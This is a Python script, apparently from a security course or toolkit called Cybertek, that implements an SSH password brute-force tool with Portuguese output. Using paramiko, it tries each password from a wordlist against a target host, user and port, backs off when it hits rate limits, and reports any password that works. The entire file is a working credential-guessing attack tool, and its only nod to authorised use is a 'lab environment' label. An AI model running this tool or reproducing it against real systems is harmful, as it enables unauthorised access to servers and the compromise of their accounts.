#!/usr/bin/env python3
"""Cybertek :: brute_ssh.py — SSH Brute Force Tool (lab environment)."""

import argparse
import paramiko
import sys
import time
import logging
from colorama import Fore, Style, init
logging.getLogger("paramiko").setLevel(logging.CRITICAL)
init(autoreset=True)

def load_wordlist(filepath):
    try:
        with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
            return [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print(f"{Fore.RED}[!] Wordlist não encontrada: {filepath}")
        sys.exit(1)

def try_ssh(host, port, username, password):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        # Timeout curto para não travar em senhas erradas
        client.connect(hostname=host, port=port, username=username, password=password, timeout=3, banner_timeout=3)
        return True
    except paramiko.AuthenticationException:
        return False # Senha errada
    except paramiko.SSHException as e:
        print(f"{Fore.YELLOW}[!] Erro SSH (possível rate limit): {e}")
        time.sleep(2) # Pausa em caso de bloqueio
        return False
    except Exception:
        return False
    finally:
        client.close()

def main():
    parser = argparse.ArgumentParser(description="Cybertek SSH Brute Forcer")
    parser.add_argument("-t", "--target", required=True, help="IP ou hostname do alvo")
    parser.add_argument("-u", "--user", required=True, help="Nome do usuário (ex: root, admin)")
    parser.add_argument("-w", "--wordlist", required=True, help="Caminho para o arquivo de senhas")
    parser.add_argument("-p", "--port", type=int, default=22, help="Porta SSH (padrão: 22)")

    args = parser.parse_args()

    print(f"{Fore.CYAN}==========================================")
    print(f"{Fore.CYAN} CYBERTEK :: SSH BRUTE FORCE")
    print(f"{Fore.CYAN}==========================================")
    print(f"{Fore.WHITE}Alvo: {args.target}:{args.port}")
    print(f"{Fore.WHITE}Usuário: {args.user}")
    
    passwords = load_wordlist(args.wordlist)
    print(f"{Fore.WHITE}Wordlist: {len(passwords)} senhas carregadas.\n")

    for i, password in enumerate(passwords, 1):
        sys.stdout.write(f"\r{Fore.YELLOW}[*] Tentando ({i}/{len(passwords)}): {password[:20]}...")
        sys.stdout.flush()

        if try_ssh(args.target, args.port, args.user, password):
            print(f"\n\n{Fore.GREEN}[+] SENHA ENCONTRADA: {password}")
            print(f"{Fore.GREEN}[+] Acesso concedido ao usuário '{args.user}' em {args.target}")
            sys.exit(0)
        
        # Pequena pausa para não fritar o servidor (rate limit)
        time.sleep(0.1)
        
    print(f"\n\n{Fore.RED}[-] Nenhuma senha da wordlist funcionou.")

if __name__ == "__main__":
    main()
